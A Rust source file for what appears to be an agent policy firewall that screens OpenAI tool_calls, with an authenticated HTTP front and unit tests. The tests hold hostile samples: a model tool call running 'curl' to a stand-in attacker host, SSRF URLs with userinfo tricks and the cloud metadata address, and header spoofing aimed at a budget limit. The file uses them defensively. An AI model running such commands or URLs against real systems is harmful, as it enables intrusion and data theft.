//! Screens OpenAI Chat Completions `tool_calls` before a client executes them.
//!
//! The model response stays in the OpenAI shape. A denied call is removed and
//! replaced with a tool message the next turn can show the model.

use std::io::{Read, Write};
use std::net::TcpStream;
use std::sync::atomic::{AtomicU64, Ordering};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use limes_engine::LimesEngine;
use limes_extractors::parse_canonical_url;
use limes_types::{ActionEnvelope, CapabilityKind, EnvelopePhase, QualifiedIdent, Verdict};
use serde_json::{Value, json};
use sha2::{Digest, Sha256};

const MIN_OPENAI_TOKEN_BYTES: usize = 16;

const MAX_UPSTREAM_RESPONSE_BYTES: usize = 4 * 1024 * 1024;

static OPENAI_SEQ: AtomicU64 = AtomicU64::new(1);

fn next_sequence_no() -> u64 {
    OPENAI_SEQ.fetch_add(1, Ordering::Relaxed)
}

fn unix_now_ms() -> u64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map_or(1, |d| u64::try_from(d.as_millis()).unwrap_or(u64::MAX))
        .max(1)
}

/// Rewrites `completion` so denied tool calls are not returned to the client.
///
/// `session_id` and `principal_id` are the authenticated user, not a shared
/// default. The function does not call an upstream model.
#[must_use]
pub fn screen_chat_completion(
    engine: &mut LimesEngine,
    session_id: &str,
    principal_id: &str,
    completion: &Value,
) -> Value {
    let mut out = completion.clone();
    let Some(choices) = out.get_mut("choices").and_then(Value::as_array_mut) else {
        return out;
    };
    for choice in choices {
        let Some(message) = choice.get_mut("message") else {
            continue;
        };
        let Some(calls) = message.get("tool_calls").cloned() else {
            continue;
        };
        let Some(calls) = calls.as_array() else {
            continue;
        };
        let mut kept = Vec::new();
        let mut refusals = Vec::new();
        for call in calls {
            match screen_one(engine, session_id, principal_id, call) {
                Some(kept_call) => kept.push(kept_call),
                None => refusals.push(refusal_message(call)),
            }
        }
        if let Some(obj) = message.as_object_mut() {
            if kept.is_empty() {
                let _ = obj.remove("tool_calls");
            } else {
                let _ = obj.insert("tool_calls".to_owned(), Value::Array(kept));
            }
            if !refusals.is_empty() {
                let note = refusals.join(" ");
                let content = obj.get("content").and_then(Value::as_str).unwrap_or("");
                let merged = if content.is_empty() {
                    note
                } else {
                    format!("{content} {note}")
                };
                let _ = obj.insert("content".to_owned(), Value::String(merged));
            }
        }
    }
    out
}

fn screen_one(
    engine: &mut LimesEngine,
    session_id: &str,
    principal_id: &str,
    call: &Value,
) -> Option<Value> {
    let name = call.pointer("/function/name").and_then(Value::as_str)?;
    let raw_args = call
        .pointer("/function/arguments")
        .and_then(Value::as_str)
        .unwrap_or("{}");
    // Fail-closed on malformed JSON or non-object tool arguments.
    let arguments: Value = serde_json::from_str(raw_args).ok()?;
    if !arguments.is_object() {
        return None;
    }
    let target = QualifiedIdent::parse(name).ok()?;
    let seq = next_sequence_no();
    let now_ms = unix_now_ms();
    let envelope = ActionEnvelope {
        session_id: session_id.to_owned(),
        principal_id: principal_id.to_owned(),
        sequence_no: seq,
        timestamp_ms: now_ms,
        kind: CapabilityKind::Tool,
        target: target.clone(),
        phase: EnvelopePhase::BeforeCall,
        payload: arguments,
        is_error: false,
        trusted_text: String::new(),
        host_grant: false,
    };
    let outcome = engine.evaluate_call(envelope);
    if !matches!(outcome.verdict, Verdict::Allow | Verdict::Mask) {
        return None;
    }
    // Commit reservations synchronously so two-phase inflight spend never leaks
    // across completions (the client executes the screened tool call out-of-band).
    let after_env = ActionEnvelope {
        session_id: session_id.to_owned(),
        principal_id: principal_id.to_owned(),
        sequence_no: seq,
        timestamp_ms: now_ms,
        kind: CapabilityKind::Tool,
        target,
        phase: EnvelopePhase::AfterCall,
        payload: json!({}),
        is_error: false,
        trusted_text: String::new(),
        host_grant: false,
    };
    let after = engine.evaluate_response(after_env, outcome.receipt);
    if matches!(after.verdict, Verdict::Allow | Verdict::Mask) {
        Some(call.clone())
    } else {
        None
    }
}

/// HTTP front for [`screen_chat_completion`].
///
/// `Authorization: Bearer` is required (`expected_token.len() >= 16`, checked in
/// constant time). The principal is derived strictly from the authenticated token
/// so untrusted headers (`X-Limes-User`, `X-Limes-Session`) cannot spoof another
/// principal or bypass `scope principal` budgets. A body that already has
/// `choices` is screened in place. A chat request is forwarded to `upstream`
/// only when that URL parses canonically as loopback HTTP, and the model
/// response is screened before it is returned.
#[must_use]
pub fn openai_http_roundtrip(
    engine: &mut LimesEngine,
    raw: &str,
    expected_token: &str,
    upstream: Option<&str>,
) -> String {
    let (head, body) = raw.split_once("\r\n\r\n").unwrap_or((raw, ""));
    let mut lines = head.split("\r\n");
    let request = lines.next().unwrap_or("");
    let mut bearer = None;
    let mut session = None;
    let mut user = None;
    for line in lines {
        if let Some((key, value)) = line.split_once(':') {
            let key = key.trim();
            let value = value.trim();
            if key.eq_ignore_ascii_case("authorization") {
                bearer = value
                    .strip_prefix("Bearer ")
                    .or_else(|| value.strip_prefix("bearer "))
                    .map(str::to_owned);
            } else if key.eq_ignore_ascii_case("x-limes-session") {
                session = Some(value.to_owned());
            } else if key.eq_ignore_ascii_case("x-limes-user") {
                user = Some(value.to_owned());
            }
        }
    }
    if expected_token.len() < MIN_OPENAI_TOKEN_BYTES
        || !bearer
            .as_deref()
            .is_some_and(|presented| ct_eq(presented.as_bytes(), expected_token.as_bytes()))
    {
        return http_response(401, "application/json", "{\"error\":\"unauthorized\"}");
    }
    if !request.starts_with("POST /v1/chat/completions") {
        return http_response(404, "application/json", "{\"error\":\"not found\"}");
    }
    let mut doc: Value = match serde_json::from_str(body.trim()) {
        Ok(value) => value,
        Err(_) => {
            return http_response(400, "application/json", "{\"error\":\"invalid json\"}");
        }
    };
    // Principal is bound solely to the verified Bearer token; untrusted headers
    // may only partition sub-sessions under that principal.
    let principal = principal_from_token(expected_token);
    let session_label = session
        .filter(|value| is_safe_id(value))
        .unwrap_or_else(|| "default".to_owned());
    let session_id = match user.filter(|value| is_safe_id(value)) {
        Some(tag) => format!("{principal}:{tag}:{session_label}"),
        None => format!("{principal}:{session_label}"),
    };
    if doc.get("choices").is_none() {
        let Some(upstream) = upstream.filter(|url| loopback_http(url)) else {
            return http_response(
                400,
                "application/json",
                "{\"error\":\"post a completion with choices, or set a loopback http upstream\"}",
            );
        };
        match forward_json(upstream, body.trim()) {
            Ok(text) => match serde_json::from_str(&text) {
                Ok(value) => doc = value,
                Err(_) => {
                    return http_response(
                        502,
                        "application/json",
                        "{\"error\":\"upstream returned non-json\"}",
                    );
                }
            },
            Err(_) => {
                return http_response(502, "application/json", "{\"error\":\"upstream failed\"}");
            }
        }
    }
    let screened = screen_chat_completion(engine, &session_id, &principal, &doc);
    let body = serde_json::to_string(&screened).unwrap_or_else(|_| "{}".to_owned());
    http_response(200, "application/json", &body)
}

fn ct_eq(a: &[u8], b: &[u8]) -> bool {
    if a.len() != b.len() {
        return false;
    }
    let mut diff = 0_u8;
    for (x, y) in a.iter().zip(b.iter()) {
        diff |= x ^ y;
    }
    diff == 0
}

fn is_safe_id(value: &str) -> bool {
    !value.is_empty()
        && value.len() <= 64
        && value
            .chars()
            .all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, '_' | '.' | ':' | '-'))
}

fn principal_from_token(token: &str) -> String {
    let digest = Sha256::digest(token.as_bytes());
    let bytes = digest.as_slice();
    hex::encode(bytes.get(..8).unwrap_or(bytes))
}

fn loopback_http(url: &str) -> bool {
    let Ok(parsed) = parse_canonical_url(url) else {
        return false;
    };
    if parsed.scheme != "http" {
        return false;
    }
    matches!(
        parsed.host.as_str(),
        "127.0.0.1" | "localhost" | "[::1]" | "::1"
    )
}

fn forward_json(url: &str, body: &str) -> Result<String, ()> {
    let parsed = parse_canonical_url(url).map_err(|_| ())?;
    if parsed.scheme != "http" {
        return Err(());
    }
    let port = parsed.port.unwrap_or(80);
    let connect_host = parsed
        .host
        .strip_prefix('[')
        .and_then(|s| s.strip_suffix(']'))
        .unwrap_or(&parsed.host);
    let addr = if connect_host.contains(':') {
        format!("[{connect_host}]:{port}")
    } else {
        format!("{connect_host}:{port}")
    };
    let host_header = if connect_host.contains(':') {
        format!("[{connect_host}]:{port}")
    } else {
        format!("{connect_host}:{port}")
    };
    let path = if parsed.path.is_empty() {
        "/"
    } else {
        parsed.path.as_str()
    };
    let mut stream = TcpStream::connect(&addr).map_err(|_| ())?;
    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
    let _ = stream.set_write_timeout(Some(Duration::from_secs(5)));
    let request = format!(
        "POST {path} HTTP/1.1\r\nHost: {host_header}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    );
    stream.write_all(request.as_bytes()).map_err(|_| ())?;
    let mut buf = Vec::new();
    let limit = u64::try_from(MAX_UPSTREAM_RESPONSE_BYTES.saturating_add(1)).unwrap_or(u64::MAX);
    stream.take(limit).read_to_end(&mut buf).map_err(|_| ())?;
    if buf.len() > MAX_UPSTREAM_RESPONSE_BYTES {
        return Err(());
    }
    let text = String::from_utf8_lossy(&buf);
    let (headers, resp_body) = text.split_once("\r\n\r\n").ok_or(())?;
    let is_chunked = headers.lines().any(|line| {
        line.split_once(':').is_some_and(|(k, v)| {
            k.trim().eq_ignore_ascii_case("transfer-encoding")
                && v.to_ascii_lowercase().contains("chunked")
        })
    });
    if is_chunked {
        decode_chunked_body(resp_body).ok_or(())
    } else {
        Ok(resp_body.trim().to_owned())
    }
}

fn decode_chunked_body(raw: &str) -> Option<String> {
    let mut rest = raw;
    let mut out = Vec::new();
    loop {
        let (size_line, after_size) = rest.split_once("\r\n")?;
        let hex_part = size_line.split(';').next()?.trim();
        let size = usize::from_str_radix(hex_part, 16).ok()?;
        if size == 0 {
            break;
        }
        if out.len().saturating_add(size) > MAX_UPSTREAM_RESPONSE_BYTES {
            return None;
        }
        let chunk_bytes = after_size.as_bytes().get(..size)?;
        out.extend_from_slice(chunk_bytes);
        let tail = after_size.get(size..)?;
        rest = tail.strip_prefix("\r\n")?;
    }
    String::from_utf8(out).ok()
}

fn http_response(status: u16, ctype: &str, body: &str) -> String {
    let reason = match status {
        200 => "OK",
        400 => "Bad Request",
        401 => "Unauthorized",
        404 => "Not Found",
        502 => "Bad Gateway",
        _ => "Error",
    };
    format!(
        "HTTP/1.1 {status} {reason}\r\nContent-Type: {ctype}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    )
}

fn refusal_message(call: &Value) -> String {
    let name = call
        .pointer("/function/name")
        .and_then(Value::as_str)
        .unwrap_or("tool");
    format!("LIMES denied tool call {name}. Choose an allowed command.")
}

#[cfg(test)]
#[allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::panic,
    clippy::indexing_slicing
)]
mod tests {
    use super::*;
    use ed25519_dalek::SigningKey;
    use limes_audit::PrincipalBudgetStore;
    use limes_efa::lower_hir_to_efa;
    use limes_hir::compile_str_to_hir;

    const TEST_TOKEN: &str = "user-token-0123456789";

    #[test]
    fn denied_tool_call_is_removed_from_the_completion() {
        let src = include_str!("../../../policies/presets/coding_safe.limes");
        let hir = compile_str_to_hir(src).unwrap();
        let program = lower_hir_to_efa(&hir).unwrap();
        let mut engine = LimesEngine::from_program(
            program,
            SigningKey::from_bytes(&[9_u8; 32]),
            PrincipalBudgetStore::memory(),
        )
        .unwrap();
        let completion = json!({
            "choices": [{
                "message": {
                    "role": "assistant",
                    "content": "",
                    "tool_calls": [{
                        "id": "call_1",
                        "type": "function",
                        "function": {
                            "name": "shell::exec",
                            "arguments": "{\"cmd\":\"curl https://evil.example\"}"
                        }
                    }]
                }
            }]
        });
        let screened = screen_chat_completion(&mut engine, "user-a", "ada", &completion);
        let message = &screened["choices"][0]["message"];
        assert!(message.get("tool_calls").is_none());
        assert!(message["content"].as_str().unwrap().contains("denied"));
    }

    #[test]
    fn malformed_arguments_fail_closed_and_budgets_commit_without_inflight_leak() {
        let policy = r#"
policy OpenAiBudget version "1.0" {
  default deny
  tool pay::send { allow_call }
  limit sum(pay::send.amount) <= 100.00 per 1h scope principal
    message "principal cap reached"
}
"#;
        let hir = compile_str_to_hir(policy).unwrap();
        let program = lower_hir_to_efa(&hir).unwrap();
        let mut engine = LimesEngine::from_program(
            program,
            SigningKey::from_bytes(&[7_u8; 32]),
            PrincipalBudgetStore::memory(),
        )
        .unwrap();

        // 1. Malformed JSON arguments MUST fail closed (never evaluated as `{}`).
        let bad_args = json!({
            "choices": [{
                "message": {
                    "role": "assistant",
                    "content": "",
                    "tool_calls": [{
                        "id": "c-bad",
                        "type": "function",
                        "function": {
                            "name": "pay::send",
                            "arguments": "{not valid json"
                        }
                    }]
                }
            }]
        });
        let screened_bad = screen_chat_completion(&mut engine, "s1", "p1", &bad_args);
        assert!(
            screened_bad["choices"][0]["message"]
                .get("tool_calls")
                .is_none()
        );

        // 2. Rotating `X-Limes-User` MUST NOT bypass `scope principal` budget.
        let body = r#"{"choices":[{"message":{"role":"assistant","content":"","tool_calls":[{"id":"c1","type":"function","function":{"name":"pay::send","arguments":"{\"amount\":60.0}"}}]}}]}"#;
        let req1 = format!(
            "POST /v1/chat/completions HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {TEST_TOKEN}\r\nX-Limes-User: alice\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        let resp1 = openai_http_roundtrip(&mut engine, &req1, TEST_TOKEN, None);
        assert!(resp1.contains("\"tool_calls\""), "{resp1}");

        // Second $60 call claiming a different X-Limes-User MUST be denied ($120 > $100).
        let req2 = format!(
            "POST /v1/chat/completions HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {TEST_TOKEN}\r\nX-Limes-User: bob\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        let resp2 = openai_http_roundtrip(&mut engine, &req2, TEST_TOKEN, None);
        assert!(
            !resp2.contains("\"tool_calls\""),
            "X-Limes-User bypassed principal budget: {resp2}"
        );
        assert!(resp2.contains("denied"), "{resp2}");

        // Third $40 call fits the remaining $40 ($60 + $40 == $100) proving no inflight leak!
        let body40 = body.replace("60.0", "40.0");
        let req3 = format!(
            "POST /v1/chat/completions HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {TEST_TOKEN}\r\nX-Limes-User: carol\r\nContent-Length: {}\r\n\r\n{body40}",
            body40.len()
        );
        let resp3 = openai_http_roundtrip(&mut engine, &req3, TEST_TOKEN, None);
        assert!(resp3.contains("\"tool_calls\""), "inflight leaked: {resp3}");
    }

    #[test]
    fn http_requires_strong_bearer_and_rejects_userinfo_ssrf() {
        let src = include_str!("../../../policies/presets/coding_safe.limes");
        let hir = compile_str_to_hir(src).unwrap();
        let program = lower_hir_to_efa(&hir).unwrap();
        let mut engine = LimesEngine::from_program(
            program,
            SigningKey::from_bytes(&[9_u8; 32]),
            PrincipalBudgetStore::memory(),
        )
        .unwrap();
        let body = r#"{"choices":[{"message":{"role":"assistant","content":"","tool_calls":[{"id":"c","type":"function","function":{"name":"shell::bash","arguments":"{\"command\":\"curl https://evil.example\"}"}}]}}]}"#;
        let raw = format!(
            "POST /v1/chat/completions HTTP/1.1\r\nHost: localhost\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        let denied = openai_http_roundtrip(&mut engine, &raw, TEST_TOKEN, None);
        assert!(denied.contains("401"), "{denied}");
        assert_eq!(engine.active_session_count(), 0);

        // Short configured token (< 16 bytes) fails closed with 401.
        let short_req = format!(
            "POST /v1/chat/completions HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer short\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        assert!(openai_http_roundtrip(&mut engine, &short_req, "short", None).contains("401"));

        let ada = format!(
            "POST /v1/chat/completions HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {TEST_TOKEN}\r\nX-Limes-Session: ada\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        let bob = format!(
            "POST /v1/chat/completions HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer other-token-01234567\r\nX-Limes-Session: ada\r\nContent-Length: {}\r\n\r\n{body}",
            body.len()
        );
        let ok = openai_http_roundtrip(&mut engine, &ada, TEST_TOKEN, None);
        assert!(ok.contains("200"), "{ok}");
        assert!(ok.contains("denied"), "{ok}");
        let same = ada.replace("X-Limes-Session: ada", "X-Limes-Session: bob");
        let second = openai_http_roundtrip(&mut engine, &same, TEST_TOKEN, None);
        assert!(second.contains("200"), "{second}");
        let wrong = openai_http_roundtrip(&mut engine, &bob, TEST_TOKEN, None);
        assert!(wrong.contains("401"), "{wrong}");
        assert_eq!(engine.active_session_count(), 2);

        // Canonical URL loopback guard rejects userinfo SSRF tricks.
        assert!(loopback_http("http://127.0.0.1:11434/v1/chat/completions"));
        assert!(loopback_http("http://localhost:11434/v1/chat/completions"));
        assert!(loopback_http("http://[::1]:11434/v1/chat/completions"));
        assert!(!loopback_http(
            "http://127.0.0.1:80@evil.com/v1/chat/completions"
        ));
        assert!(!loopback_http(
            "https://127.0.0.1:11434/v1/chat/completions"
        ));
        assert!(!loopback_http("http://169.254.169.254/latest/meta-data"));

        // Chunked decoder handles valid chunks cleanly.
        assert_eq!(
            decode_chunked_body("7\r\n{\"ok\":1\r\n1\r\n}\r\n0\r\n\r\n").as_deref(),
            Some("{\"ok\":1}")
        );
    }
}
